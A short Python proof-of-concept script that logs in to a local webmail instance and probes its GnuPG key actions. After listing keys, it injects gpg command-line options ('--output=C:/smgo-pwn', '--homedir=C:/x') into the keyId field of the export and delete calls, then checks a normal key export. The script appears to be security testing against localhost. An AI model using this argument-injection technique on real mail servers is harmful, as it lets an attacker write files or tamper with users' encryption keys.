import os
import os, json, urllib.request, http.cookiejar
BASE="http://127.0.0.1:18100"
cj=http.cookiejar.CookieJar(); op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
def post(a,pl):
    b=dict(pl); b["Action"]=a
    req=urllib.request.Request(BASE+"/?/Json/&q[]=/0/"+a,data=json.dumps(b).encode(),headers={"Content-Type":"application/json","X-SM-Token":TOKEN})
    return json.loads(op.open(req).read())
ad=json.loads(op.open(BASE+"/?/AppData/").read()); TOKEN=ad["System"]["token"]
post("Login",{"Email":"test1@example.com","Password":os.environ.get("SM_TEST_PASS1",""),"XToken":TOKEN,"Language":"en","SignMe":"DefaultOff"})
ad=json.loads(op.open(BASE+"/?/AppData/").read()); TOKEN=ad["System"]["token"]

keys = post("GnupgGetKeys", {})
res = keys.get("Result") or {}
pub = res.get("public") or []; priv = res.get("private") or []
print("keys:", len(pub), "pub", len(priv), "priv")
print("sample:", json.dumps(pub[0], ensure_ascii=False)[:200] if pub else "none")
import re
kid = None
for k in pub+priv:
    m = re.search(r"([0-9A-F]{16,40})", json.dumps(k))
    if m: kid = m.group(1); break
print("first keyid:", kid)

r = post("GnupgExportKey", {"keyId": "--output=C:/smgo-pwn", "passphrase": ""})
print("inject export ->", str(r)[:140])
r = post("GnupgDeleteKey", {"keyId": "--homedir=C:/x", "isPrivate": False})
print("inject delete ->", str(r)[:140])
if kid:
    r = post("GnupgExportKey", {"keyId": kid, "passphrase": ""})
    ok = isinstance(r.get("Result"), str) and "PGP PUBLIC" in r["Result"]
    print("real export ->", ok)
